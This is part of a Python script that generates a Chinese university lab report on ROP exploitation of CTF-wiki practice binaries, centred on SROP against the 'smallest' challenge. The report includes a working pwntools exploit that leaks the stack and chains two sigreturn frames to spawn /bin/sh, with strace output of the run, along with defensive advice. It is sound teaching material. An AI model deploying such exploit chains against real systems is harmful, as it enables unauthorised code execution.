    figure(doc, "srop_frame.png", "x86-64 Signal Frame（sigcontext）的关键字段与偏移", 14.5)
    para(doc,
         "在 x86-64 的 `struct sigcontext` 中，字段依次为 r8、r9、r10、r11、r12、r13、r14、r15、"
         "rdi、rsi、rbp、rbx、rdx、rax、rcx、rsp、rip、eflags、cs/gs/fs、err/trapno、oldmask、"
         "cr2、fpstate 以及 8 个 reserved。对 SROP 来说，最重要的是 rax（系统调用号）、rdi/rsi/rdx"
         "（前三个参数）、rsp（恢复后的栈指针）和 rip（恢复后的指令指针）。")

    heading(doc, "4.3  利用链设计", 2)
    para(doc,
         "整个利用分为四个阶段，核心是“用 read 的返回值设置 rax”。")
    figure(doc, "srop_flow.png", "smallest + SROP 的四阶段控制流", 16.0)
    bullets(doc, [
        "**阶段 1：把三个 start 地址写到栈上。** 发送 `p64(0x4000b0) * 3`；第一次 read 读入 "
        "24 字节，ret 弹出第一个 start，rsp 上移 8 字节；start 再次执行 read。",
        "**阶段 2：部分覆盖返回地址，泄露栈。** 只发送 1 字节 `0xb3`。它覆盖第二个 start 地址的"
        "最低字节（0xb0→0xb3），使返回地址变成 0x4000b3，跳过 `xor rax,rax`；此时 rax 仍是上一次 "
        "read 的返回值 1，于是执行 `write(1, rsp, 0x400)`，把栈内容打印出来。",
        "**阶段 3：用 sigreturn 构造 read。** 从泄露数据中取出一个栈地址 stack；构造第一帧："
        "rax=SYS_read、rdi=0、rsi=stack、rdx=0x400、rsp=stack、rip=0x4000be。发送帧后，再发送 "
        "15 字节的 `p64(0x4000be) + b\"b\"*7`，让 read 返回 15，从而触发 rt_sigreturn。",
        "**阶段 4：execve。** 第一帧恢复后执行 read(0, stack, 0x400)，把第二帧写到 stack；"
        "第二帧设置 rax=SYS_execve、rdi=stack+str_off、rsi=0、rdx=0、rsp=stack、rip=0x4000be。"
        "再次用 15 字节触发 sigreturn，内核执行 execve(\"/bin/sh\", NULL, NULL)。",
    ])
    para(doc,
         "这里有两个容易忽略的细节。第一，sigreturn 恢复时使用的帧从当前 rsp 开始，而不是从"
         "某个固定地址；因此第一帧的 rsp 必须指向我们写入第二帧的 stack 地址。第二，第二次 "
         "`p64(syscall_ret)+b\"b\"*7` 会覆盖帧的首 7 个字节，也就是 r8 字段；r8 不参与 read/execve，"
         "所以这种“故意破坏”是安全的，而且正好让 read 返回 15。")

    heading(doc, "4.4  pwntools 实现与关键细节", 2)
    code_block(doc, """START = 0x4000B0
SYSCALL_RET = 0x4000BE

sh.send(p64(START) * 3)
time.sleep(0.2)
sh.send(p8((START + 3) & 0xFF))          # 0xb3，部分覆盖返回地址

leak_blob = sh.recvn(0x400)
stack_addr = u64(leak_blob[8:16]) & ~0xF

frame = SigreturnFrame()
frame.rax = constants.SYS_read
frame.rdi = 0
frame.rsi = stack_addr
frame.rdx = 0x400
frame.rsp = stack_addr
frame.rip = SYSCALL_RET
sh.send(p64(START) + b"a" * 8 + bytes(frame))
time.sleep(0.2)
sh.send(p64(SYSCALL_RET) + b"b" * 7)     # rax=15 -> rt_sigreturn

frame2 = SigreturnFrame()
frame2.rax = constants.SYS_execve
frame2.rsi = 0
frame2.rdx = 0
frame2.rsp = stack_addr
frame2.rip = SYSCALL_RET
frame_payload = p64(START) + b"b" * 8 + bytes(frame2)
str_off = len(frame_payload)             # 当前 pwntools 为 320 (0x140)
frame2.rdi = stack_addr + str_off
frame_payload = p64(START) + b"b" * 8 + bytes(frame2)
sh.send(frame_payload + b"/bin/sh\\x00")
time.sleep(0.2)
sh.send(p64(SYSCALL_RET) + b"b" * 7)""")
    para(doc,
         "**坑点 1：帧长度不是固定的 0x120。** 旧版 pwntools 的 SigreturnFrame 约 0xf8 字节，"
         "很多 writeup 把 `/bin/sh` 硬编码在 `stack+0x120`。当前 pwntools 的帧是 304 字节，"
         "`p64(start)+8+frame` 共 320 字节（0x140）。如果仍把 rdi 设为 stack+0x120，会指向帧内部的"
         "全零区域，strace 中表现为 `execve(\"\", NULL, NULL) = -1 ENOENT`。本实验改为动态计算 "
         "`str_off = len(frame_payload)`，问题消失。")
    para(doc,
         "**坑点 2：read 的时序竞争。** read 是“有多少读多少”。如果第一次 read 执行时，后续的 "
         "0xb3 或帧数据已经进入管道，它会一次性读走，导致 rsp 偏移错位、泄露地址不再是预期字段。"
         "本实验在每次 send 后加入 0.2 秒 sleep，保证第一次 read 只消费 24 字节、第二次只消费 "
         "1 字节。这个问题在本地快速运行时尤其明显，也是很多 SROP 脚本“有时成功、有时失败”的原因。")

    heading(doc, "4.5  调试与验证", 2)
    para(doc,
         "为了确认每个阶段确实按预期执行，本实验用 strace 跟踪 read、write、rt_sigreturn 和 execve。"
         "关键系统调用序列如下（节选）：")
    code_block(doc, """read(0, "\\260\\0@\\0\\0\\0\\0\\0..." , 1024) = 24
read(0, "\\263", 1024)                    = 1
write(1, "\\260\\0@\\0\\0\\0\\0\\0\\230\\365..." , 1024) = 1024
read(0, "\\260\\0@\\0\\0\\0\\0\\0aaaaaaaa..." , 1024) = 320
read(0, "\\276\\0@\\0\\0\\0\\0\\0bbbbbbb", 1024) = 15
rt_sigreturn({mask=[]})                  = 0
read(0, "\\260\\0@\\0\\0\\0\\0\\0bbbbbbbb..." , 1024) = 328
read(0, "\\276\\0@\\0\\0\\0\\0\\0bbbbbbb", 1024) = 15
rt_sigreturn({mask=[]})                  = 59
execve("/bin/sh", NULL, NULL)            = 0""")
    para(doc,
         "这段 trace 清楚地展示了 rax 的三种取值：第一次 rt_sigreturn 返回 0（SYS_read），"
         "第二次返回 59（SYS_execve）；两次 15 字节的 read 分别把 rax 设置为 15，从而触发 "
         "rt_sigreturn。最终 execve 的返回值为 0，脚本拿到 shell 并执行 `PWNED_2A`。")
    figure(doc, "term_srop.png", "SROP 实际运行结果", 14.5)

    heading(doc, "4.6  与 ret2csu、ret2dlresolve 的比较", 2)
    para(doc,
         "中级 ROP 的 ret2csu 利用 `__libc_csu_init` 中的通用 gadget 设置 rdx、rsi、edi，"
         "适合 64 位程序中缺少寄存器 gadget 的场景；但它依赖该函数存在，而 glibc 2.34 之后很多"
         "发行版已经不再生成 `__libc_csu_init`，因此在 Ubuntu 22.04 上直接复现会遇到困难。"
         "ret2dlresolve 则通过伪造动态链接器的重定位结构来解析任意符号，不需要 libc 泄露，"
         "但需要控制 bss 与 `read` 等原语。")
    para(doc,
         "SROP 的优势是“一次 sigreturn 设置全部寄存器”，不需要寻找大量 pop gadget，也不需要 "
         "libc；缺点是需要一个能控制 rax 的原语（通常是 read 的返回值）、需要足够的栈空间放下 "
         "Signal Frame，并且需要知道栈地址。对于 smallest 这种只有 read 的极简程序，SROP 几乎是"
         "唯一可行的优雅解法。")
    table(doc,
          ["技术", "核心原语", "前提", "本题适用性"],
          [["ret2csu", "__libc_csu_init gadget", "存在 csu 函数，64 位", "本题无 csu，且为 64 位静态"],
           ["ret2dlresolve", "伪造 reloc/sym/strtab", "可控 bss、read、PLT0", "需要额外布局，体积较大"],
           ["SROP", "rt_sigreturn + Signal Frame", "可控栈、可控 rax、syscall", "完全适用，链最短"]],
          widths=[3.2, 5.0, 5.0, 3.0], caption="三种高级 ROP 技术对比")

    heading(doc, "4.7  方法论总结", 2)
    para(doc,
         "复现 SROP 的过程可以抽象为四步：第一，找原语——程序能读、能写、能触发 syscall 吗？"
         "第二，找 rax 控制点——本题是 read 的返回值，其他题目可能是函数返回值、`pop rax; ret` "
         "或 `xor eax,eax`。第三，构造帧——先明确目标系统调用需要哪些寄存器，再把它们填入 "
         "Signal Frame，特别注意 rsp 与 rip。第四，处理环境差异——帧长度、栈对齐、read 时序、"
         "内核版本都会影响成功率，必须用 strace/gdb 观察真实行为，而不是照抄 writeup。")
    para(doc,
         "防御方面，SROP 的根源是“内核盲信用户栈上的 Signal Frame”。现代内核已经加入了一些"
         "缓解措施（如信号帧的随机化、`CONFIG_...` 检查），但在 CTF 与教学环境中 sigreturn 仍然"
         "可用。更通用的防御是消除栈溢出本身：使用 `fgets`/`scanf` 限制长度、开启 Canary 与 PIE、"
         "启用 Full RELRO、使用 `-fstack-protector-strong` 与 `FORTIFY_SOURCE`，并在系统层面"
         "启用 seccomp 限制可用的系统调用。")

    # 5
    heading(doc, "5  总结", 1)
    para(doc,
         "本实验从 32 位栈溢出出发，依次完成了 ret2text、ret2shellcode、ret2syscall 与三道 "
         "ret2libc，覆盖了“复用代码”“写入 shellcode”“直接系统调用”“泄露 libc 后二次利用”四类"
         "典型思路；随后以 smallest 为例完成了 SROP 的复现与原理分析。六道基础题与 SROP 均已在 "
         "Ubuntu 22.04 上实际打通，日志与截图见 `docs/logs/` 与 `docs/figures/`。")
    para(doc,
         "实验中最有价值的经验有三点：第一，偏移必须从真实二进制中推导，不能只看源码；第二，"
         "现代内核与旧 writeup 的环境差异（RWX 数据段、`__libc_csu_init` 消失、pwntools 帧长度）"
         "会直接导致利用失败，必须理解原理而不是背 payload；第三，read 的“有多少读多少”会带来"
         "时序竞争，SROP 这类多阶段利用尤其需要控制发送节奏。")

    # 6
    heading(doc, "6  参考资料", 1)
    bullets(doc, [
        "CTF-wiki：基本 ROP，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/",
        "CTF-wiki：中级 ROP，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/",
        "CTF-wiki：高级 ROP / SROP，https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/srop/",
        "CTF-wiki 题目仓库：https://github.com/ctf-wiki/ctf-challenges",
        "Erik Bosman, Framing Signals — A Return to Portable Shellcode, Oakland 2014",
        "《深入理解计算机系统》第 3 版，第 7 章链接、第 8 章异常控制流",
        "pwntools 文档：https://docs.pwntools.com/",
        "Nightmare：https://guyinatuxedo.github.io/rop.html",
    ])

    heading(doc, "附录 A  复现命令", 1)
    code_block(doc, """# 1. 安装 32 位运行库与 pwntools（Ubuntu 22.04）
sudo apt install gcc-multilib libc6-i386 libc6-dev-i386
python3 -m pip install pwntools lief

# 2. 下载官方靶程序（并恢复 ret2shellcode 的 RWX 数据段）
bash src/fetch_binaries.sh

# 3. 一键运行全部利用，日志写入 docs/logs/
bash src/run_all.sh

# 4. 单独运行某一题（INTERACTIVE=1 可进入交互 shell）
cd src/exp && python3 exp_ret2libc3.py
cd src/exp && INTERACTIVE=1 python3 exp_srop.py""")
    para(doc, f"Git 仓库：{args.git}", first_line=False)
    para(doc, "提交包命名：尹京鹏_202628015059026_EX2A.zip（源码、演示视频、报告）。",
         first_line=False)

    out = os.path.join(DOCS, "实验2A_报告.docx")
    doc.save(out)
    return out


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--name", default="尹京鹏")
    parser.add_argument("--sid", default="202628015059026")
    parser.add_argument("--git", default="https://github.com/yjpzuishuai/ucas-ex2a")
    args = parser.parse_args()
    out = build(args)
    print("written:", out)


if __name__ == "__main__":
    main()
